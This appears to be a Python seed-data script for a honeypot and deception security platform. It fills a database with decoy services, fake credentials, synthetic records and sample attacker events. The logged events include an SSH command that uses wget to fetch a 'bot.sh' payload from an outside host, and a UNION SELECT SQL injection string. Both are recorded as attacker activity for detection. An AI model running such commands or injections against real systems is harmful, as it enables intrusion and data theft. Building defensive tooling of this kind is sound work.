import json
from datetime import datetime, timedelta, timezone
from sqlalchemy.orm import Session

from app.models import (
    CloudAccessEvent,
    CloudDecoyResource,
    DecoyCustomer,
    DecoyEmployee,
    DecoyQueryLog,
    DecoyWebEvent,
    Honeyfile,
    HoneyfileAccessLog,
    HoneynetEdge,
    HoneynetNode,
    Honeypot,
    HoneypotEvent,
    Honeytoken,
    HoneytokenTrigger,
    LateralMovementLog,
    NetworkEvent,
    SecurityAlert,
    SecurityReport,
    ThreatAnalysis,
)
from app.services.honeyfile_watcher import honeyfile_watcher
from app.services.ml_engine import ml_engine


def seed_initial_data(db: Session):
    if db.query(Honeypot).count() > 0:
        # Ensure honeyfiles exist on disk
        for hf in db.query(Honeyfile).all():
            honeyfile_watcher.ensure_file_on_disk(hf.filename, hf.classification, hf.decoy_category)
        return

    now = datetime.now(timezone.utc).replace(tzinfo=None)

    # Module 01: Cloud Honeypots
    hp_ssh = Honeypot(
        name="aws-ec2-ssh-decoy-01",
        service_type="SSH",
        host="127.0.0.1",
        port=2222,
        status="active",
        tool="Cowrie / Built-in",
        cloud_region="us-east-1",
        aws_instance_id="i-0a9f23b18c44dec01",
        interactions_count=48,
    )
    hp_http = Honeypot(
        name="aws-ec2-http-portal-02",
        service_type="HTTP",
        host="127.0.0.1",
        port=8888,
        status="active",
        tool="Built-in / Heralding",
        cloud_region="us-east-1",
        aws_instance_id="i-0b44e19a7d22dec02",
        interactions_count=31,
    )
    hp_https = Honeypot(
        name="aws-alb-https-api-decoy",
        service_type="HTTPS",
        host="10.20.2.15",
        port=443,
        status="active",
        tool="Heralding",
        cloud_region="ap-south-1",
        aws_instance_id="i-0c81d44a1188dec03",
        interactions_count=19,
    )
    db.add_all([hp_ssh, hp_http, hp_https])
    db.flush()

    db.add_all([
        HoneypotEvent(
            honeypot_id=hp_ssh.id,
            source_ip="185.220.101.45",
            source_port=54122,
            username="root",
            password_attempted="toor2026",
            command_or_path="uname -a; wget http://198.51.100.77/bot.sh",
            user_agent="SSH-2.0-libssh_0.9.6",
            tool_source="cowrie",
            risk_score=89.5,
            severity="Critical",
            created_at=now - timedelta(hours=3, minutes=20),
        ),
        HoneypotEvent(
            honeypot_id=hp_http.id,
            source_ip="45.155.205.91",
            source_port=49811,
            username="admin",
            password_attempted="Admin#1234",
            command_or_path="POST /wp-login.php",
            user_agent="python-requests/2.31.0",
            tool_source="live_http",
            risk_score=74.0,
            severity="High",
            created_at=now - timedelta(hours=1, minutes=45),
        ),
        HoneypotEvent(
            honeypot_id=hp_https.id,
            source_ip="103.75.201.14",
            source_port=60114,
            username="deploy",
            password_attempted="Deploy@Prod",
            command_or_path="GET /.env",
            user_agent="curl/8.4.0",
            tool_source="heralding",
            risk_score=81.2,
            severity="High",
            created_at=now - timedelta(minutes=38),
        ),
    ])

    # Module 02: Honeynet Topology
    n1 = HoneynetNode(node_name="Edge-GW-Decoy", role="Gateway", subnet="10.20.0.0/24", ip_address="10.20.0.10", honeypot_id=hp_http.id, pos_x=90, pos_y=150)
    n2 = HoneynetNode(node_name="DMZ-Web-Decoy", role="DMZ", subnet="10.20.1.0/24", ip_address="10.20.1.25", honeypot_id=hp_https.id, pos_x=290, pos_y=80)
    n3 = HoneynetNode(node_name="SSH-Bastion-Trap", role="Internal Server", subnet="10.20.2.0/24", ip_address="10.20.2.15", honeypot_id=hp_ssh.id, pos_x=290, pos_y=230)
    n4 = HoneynetNode(node_name="Decoy-Core-DB", role="Database Decoy", subnet="10.20.3.0/24", ip_address="10.20.3.50", pos_x=510, pos_y=150)
    n5 = HoneynetNode(node_name="Decoy-AD-Controller", role="Domain Controller", subnet="10.20.4.0/24", ip_address="10.20.4.10", pos_x=700, pos_y=150)
    db.add_all([n1, n2, n3, n4, n5])
    db.flush()

    db.add_all([
        HoneynetEdge(source_node_id=n1.id, target_node_id=n2.id, protocol="HTTPS", port=443, suspicious_hops=4, last_traversal_at=now - timedelta(hours=2)),
        HoneynetEdge(source_node_id=n1.id, target_node_id=n3.id, protocol="SSH", port=22, suspicious_hops=7, last_traversal_at=now - timedelta(hours=1)),
        HoneynetEdge(source_node_id=n2.id, target_node_id=n4.id, protocol="PostgreSQL", port=5432, suspicious_hops=3, last_traversal_at=now - timedelta(minutes=50)),
        HoneynetEdge(source_node_id=n3.id, target_node_id=n4.id, protocol="SSH", port=22, suspicious_hops=2),
        HoneynetEdge(source_node_id=n4.id, target_node_id=n5.id, protocol="LDAP", port=389, suspicious_hops=5, last_traversal_at=now - timedelta(minutes=25)),
    ])
    db.add(LateralMovementLog(
        attacker_ip="185.220.101.45",
        from_node="SSH-Bastion-Trap",
        to_node="Decoy-Core-DB",
        protocol="SSH",
        technique="T1021.004 SSH Key Pivoting",
        severity="Critical",
        detected_at=now - timedelta(minutes=40),
    ))

    # Module 03: Honeytokens
    ht1 = Honeytoken(
        name="AWS Root Backup Key (Decoy)",
        token_type="AWS_ACCESS_KEY",
        token_value="AKIAIOSFODNN7DECOY99",
        decoy_username="aws_backup_svc",
        placed_location="/etc/aws/credentials.bak",
        status="triggered",
        trigger_count=3,
        last_triggered_ip="194.26.135.88",
        last_triggered_at=now - timedelta(minutes=55),
    )
    ht2 = Honeytoken(
        name="Internal Billing Canary API Key",
        token_type="API_KEY",
        token_value="dtk_live_99a81f00c7decoy44b12",
        decoy_username="billing_exporter",
        placed_location="/var/www/portal/.env",
        status="armed",
        trigger_count=0,
    )
    ht3 = Honeytoken(
        name="Finance DB Readonly Credential",
        token_type="DB_CREDENTIAL",
        token_value="pg_decoy_token_8831a7f",
        decoy_username="fin_audit_ro",
        placed_location="Confluence Wiki / DB-Guide",
        status="armed",
        trigger_count=0,
    )
    db.add_all([ht1, ht2, ht3])
    db.flush()
    db.add(HoneytokenTrigger(
        honeytoken_id=ht1.id,
        source_ip="194.26.135.88",
        user_agent="aws-cli/2.15.4 Python/3.12",
        context="Attempted sts:GetCallerIdentity with decoy AKIA key",
        triggered_at=now - timedelta(minutes=55),
    ))

    # Module 04: Honeyfiles (actual files on disk!)
    hf_specs = [
        ("AWS_Root_Credentials_Backup.txt", "Top Secret", "Cloud Keys"),
        ("Q4_Board_Merger_Financials.csv", "Confidential", "Financials"),
        ("Executive_Payroll_2026.csv", "Restricted", "HR Payroll"),
        ("Internal_VPN_Private_Key.pem", "Top Secret", "Cloud Keys"),
    ]
    for idx, (fname, cls, cat) in enumerate(hf_specs):
        fpath, sha, sz = honeyfile_watcher.ensure_file_on_disk(fname, cls, cat)
        hf = Honeyfile(
            filename=fname,
            file_path=str(fpath),
            classification=cls,
            decoy_category=cat,
            sha256_hash=sha,
            size_bytes=sz,
            access_count=2 if idx == 0 else 0,
            integrity_status="accessed" if idx == 0 else "intact",
            last_accessed_by="91.132.147.22" if idx == 0 else "",
            last_accessed_at=now - timedelta(minutes=30) if idx == 0 else None,
        )
        db.add(hf)
        db.flush()
        if idx == 0:
            db.add(HoneyfileAccessLog(
                honeyfile_id=hf.id,
                event_type="DOWNLOAD",
                source_ip="91.132.147.22",
                actor="anonymous_smb_probe",
                details="Decoy credentials file downloaded from trap share",
                created_at=now - timedelta(minutes=30),
            ))

    # Module 05: Decoy Database Synthetic Records
    customers = [
        ("Aaravindh Krishnan", "a.krishnan@example-corp.test", "+1-555-0141", "ACCT-DECOY-8810", "Platinum", 142500.00),
        ("Meenakshi Sundaram", "m.sundaram@example-corp.test", "+1-555-0142", "ACCT-DECOY-8811", "Enterprise", 892300.50),
        ("Elena Rostova", "e.rostova@example-corp.test", "+1-555-0143", "ACCT-DECOY-8812", "Gold", 54120.75),
        ("Marcus Vance", "m.vance@example-corp.test", "+1-555-0144", "ACCT-DECOY-8813", "Platinum", 310400.00),
        ("Priya Nair", "p.nair@example-corp.test", "+1-555-0145", "ACCT-DECOY-8814", "Enterprise", 670900.25),
    ]
    for fn, em, ph, acc, tier, bal in customers:
        db.add(DecoyCustomer(full_name=fn, email=em, phone=ph, account_number=acc, credit_tier=tier, balance_usd=bal, is_synthetic=True))

    employees = [
        ("EMP-DEC-101", "Vikramaditya Rao", "Cloud Security", "Principal Architect", "v.rao@decoy-internal.test", "$195k-$220k"),
        ("EMP-DEC-102", "Nandini Balasubramanian", "Finance", "VP Treasury", "n.bala@decoy-internal.test", "$230k-$260k"),
        ("EMP-DEC-103", "David Chen", "Platform Engineering", "Staff SRE", "d.chen@decoy-internal.test", "$180k-$205k"),
        ("EMP-DEC-104", "Sophia Martinez", "Human Resources", "HR Director", "s.martinez@decoy-internal.test", "$160k-$185k"),
    ]
    for code, fn, dept, role, em, sal in employees:
        db.add(DecoyEmployee(employee_code=code, full_name=fn, department=dept, role=role, email=em, salary_band=sal, is_synthetic=True))

    db.add(DecoyQueryLog(
        source_ip="103.75.201.14",
        db_user="app_readonly",
        query_text="SELECT * FROM decoy_customers WHERE id = 1 OR 1=1 UNION SELECT employee_code, salary_band FROM decoy_employees--",
        is_suspicious=True,
        attack_type="SQL_INJECTION",
        rows_returned=5,
        risk_score=94.0,
        created_at=now - timedelta(minutes=22),
    ))

    # Module 06: Decoy Web Application Events
    db.add_all([
        DecoyWebEvent(
            portal_type="admin_portal",
            endpoint="/decoy-portal/admin/login",
            method="POST",
            source_ip="45.155.205.91",
            username_attempted="superadmin",
            headers_summary="User-Agent: Hydra/9.5",
            payload='{"username":"superadmin","password":"***"}',
            is_suspicious=True,
            attack_type="Admin Portal Brute Force",
            status_code=401,
            created_at=now - timedelta(hours=2),
        ),
        DecoyWebEvent(
            portal_type="decoy_api",
            endpoint="/api/decoy/v1/internal/users/export",
            method="GET",
            source_ip="185.156.73.54",
            username_attempted="bearer_token_probe",
            headers_summary="User-Agent: Nuclei - Open-source project",
            payload="",
            is_suspicious=True,
            attack_type="Sensitive API Enumeration",
            status_code=403,
            created_at=now - timedelta(minutes=18),
        ),
    ])

    # Module 07: Cloud Decoy Infrastructure (AWS EC2, S3, Lambda, SQS, CloudWatch)
    c1 = CloudDecoyResource(resource_name="ec2-decoy-bastion-east", resource_type="EC2", aws_resource_id="i-0a9f23b18c44dec01", region="us-east-1", status="running", access_count=14, last_event="SSH probe intercepted")
    c2 = CloudDecoyResource(resource_name="s3-decoy-corp-confidential", resource_type="S3", aws_resource_id="arn:aws:s3:::decoy-corp-confidential-vault", region="us-east-1", status="monitored", access_count=9, last_event="ListObjectsV2 denied & logged")
    c3 = CloudDecoyResource(resource_name="lambda-deception-alert-enricher", resource_type="Lambda", aws_resource_id="arn:aws:lambda:us-east-1:000000000000:function:deception-alert-enricher", region="us-east-1", status="active", access_count=27, last_event="Processed SQS alert batch")
    c4 = CloudDecoyResource(resource_name="sqs-deception-events-queue", resource_type="SQS", aws_resource_id="https://sqs.us-east-1.amazonaws.com/000000000000/deception-alerts", region="us-east-1", status="active", access_count=33, last_event="Alert message queued")
    c5 = CloudDecoyResource(resource_name="cw-deception-telemetry-group", resource_type="CloudWatch", aws_resource_id="/deception-platform/security-events", region="us-east-1", status="streaming", access_count=61, last_event="Metric Alerts_Critical emitted")
    db.add_all([c1, c2, c3, c4, c5])
    db.flush()
    db.add(CloudAccessEvent(
        resource_id=c2.id,
        principal="arn:aws:iam::123456789012:user/external-probe",
        source_ip="194.26.135.88",
        action="s3:GetObject decoy-corp-confidential-vault/aws-keys.csv",
        status="Blocked & Alerted",
        is_suspicious=True,
        created_at=now - timedelta(minutes=52),
    ))

    # Module 08: Network Monitoring & IDS (Suricata / Zeek)
    db.add_all([
        NetworkEvent(
            source_tool="Suricata",
            src_ip="45.83.64.11",
            src_port=51200,
            dest_ip="10.20.1.25",
            dest_port=22,
            protocol="TCP",
            signature="ET SCAN Nmap Scripting Engine User-Agent Detected",
            bytes_transferred=4280,
            is_port_scan=True,
            severity="High",
            created_at=now - timedelta(hours=4),
        ),
        NetworkEvent(
            source_tool="Zeek",
            src_ip="185.220.101.45",
            src_port=48102,
            dest_ip="10.20.2.15",
            dest_port=22,
            protocol="TCP",
            signature="Zeek SSH brute-force connection pattern state=S0",
            bytes_transferred=19420,
            is_port_scan=False,
            severity="Critical",
            created_at=now - timedelta(hours=2, minutes=15),
        ),
        NetworkEvent(
            source_tool="PortScanner",
            src_ip="91.132.147.22",
            src_port=39210,
            dest_ip="10.20.3.50",
            dest_port=5432,
            protocol="TCP",
            signature="Multi-port horizontal sweep (21,22,80,443,3306,5432)",
            bytes_transferred=1280,
            is_port_scan=True,
            severity="High",
            created_at=now - timedelta(minutes=42),
        ),
    ])

    # Module 09: ML Threat Analyses
    seed_ml_vectors = [
        ("M01 Cloud Honeypot", "185.220.101.45", "Cowrie SSH brute force + wget payload", {"failed_logins": 42, "unique_ports_scanned": 3, "payload_suspicious_score": 0.91, "honeytoken_triggered": 0, "honeyfile_accessed": 0, "lateral_hops": 2, "requests_per_min": 88, "sql_injection_markers": 0}, timedelta(hours=5)),
        ("M03 Honeytoken Management", "194.26.135.88", "Decoy AWS AKIA key used in sts:GetCallerIdentity", {"failed_logins": 3, "unique_ports_scanned": 2, "payload_suspicious_score": 0.94, "honeytoken_triggered": 1, "honeyfile_accessed": 0, "lateral_hops": 1, "requests_per_min": 20, "sql_injection_markers": 0}, timedelta(hours=3)),
        ("M05 Decoy Database", "103.75.201.14", "UNION SELECT SQL injection on decoy_customers", {"failed_logins": 2, "unique_ports_scanned": 2, "payload_suspicious_score": 0.96, "honeytoken_triggered": 0, "honeyfile_accessed": 0, "lateral_hops": 0, "requests_per_min": 55, "sql_injection_markers": 4}, timedelta(hours=2)),
        ("M08 Network IDS", "45.83.64.11", "Suricata Nmap SYN sweep across 18 ports", {"failed_logins": 0, "unique_ports_scanned": 28, "payload_suspicious_score": 0.55, "honeytoken_triggered": 0, "honeyfile_accessed": 0, "lateral_hops": 0, "requests_per_min": 190, "sql_injection_markers": 0}, timedelta(hours=1)),
        ("M04 Honeyfile Monitoring", "91.132.147.22", "Download of AWS_Root_Credentials_Backup.txt", {"failed_logins": 4, "unique_ports_scanned": 3, "payload_suspicious_score": 0.89, "honeytoken_triggered": 0, "honeyfile_accessed": 1, "lateral_hops": 1, "requests_per_min": 18, "sql_injection_markers": 0}, timedelta(minutes=30)),
    ]
    for mod, ip, summary, feats, delta in seed_ml_vectors:
        pred = ml_engine.predict(feats)
        db.add(ThreatAnalysis(
            source_module=mod,
            source_ip=ip,
            event_summary=summary,
            predicted_category=pred["predicted_category"],
            confidence=pred["confidence"],
            anomaly_score=pred["anomaly_score"],
            risk_score=pred["risk_score"],
            severity=pred["severity"],
            mitre_tactic=pred["mitre_tactic"],
            mitre_technique=pred["mitre_technique"],
            kill_chain_stage=pred["kill_chain_stage"],
            features_json=json.dumps(pred["features"]),
            created_at=now - delta,
        ))

    # Module 10: Real-Time Alerts
    seed_alerts = [
        ("Critical", "M03", "Honeytoken Management", "194.26.135.88", "Decoy AWS Access Key Triggered", "AKIAIOSFODNN7DECOY99 invoked from external IP 194.26.135.88.", 96.5, "Investigating", timedelta(hours=5)),
        ("Critical", "M05", "Decoy Database System", "103.75.201.14", "SQL Injection Attack on Decoy Customers Table", "Detected UNION SELECT extraction payload against synthetic records.", 94.0, "Open", timedelta(hours=4)),
        ("Critical", "M04", "Honeyfile Monitoring", "91.132.147.22", "Confidential Honeyfile Downloaded", "AWS_Root_Credentials_Backup.txt accessed by unauthorized actor.", 91.2, "Open", timedelta(hours=3)),
        ("High", "M01", "Cloud Honeypot Management", "185.220.101.45", "Cowrie SSH Malware Dropper Attempt", "Attacker attempted wget payload download inside SSH honeypot.", 86.0, "Contained", timedelta(hours=2)),
        ("High", "M02", "Honeynet Management", "185.220.101.45", "Lateral Movement Across Honeynet Nodes", "SSH key pivot detected from SSH-Bastion-Trap to Decoy-Core-DB.", 83.4, "Investigating", timedelta(hours=1, minutes=20)),
        ("High", "M08", "Network Monitoring & IDS", "45.83.64.11", "Suricata Detected Aggressive Port Scan", "Horizontal TCP SYN scan targeting 28 ports in DMZ subnet.", 76.8, "Open", timedelta(minutes=45)),
        ("Medium", "M06", "Decoy Web Application", "45.155.205.91", "Decoy Admin Portal Credential Stuffing", "Repeated POST login attempts on /decoy-portal/admin/login.", 62.5, "Resolved", timedelta(minutes=25)),
    ]
    for sev, mcode, mname, ip, title, desc, score, status, delta in seed_alerts:
        db.add(SecurityAlert(
            title=title,
            description=desc,
            module_code=mcode,
            module_name=mname,
            source_ip=ip,
            severity=sev,
            risk_score=score,
            status=status,
            assigned_to="SOC Tier-2" if sev == "Critical" else "SOC Tier-1",
            created_at=now - delta,
        ))

    db.commit()

    # Module 12: Initial baseline report
    from app.services.report_generator import generate_and_save_report
    generate_and_save_report(db, period="daily", title="Initial Baseline Deception Security Report")
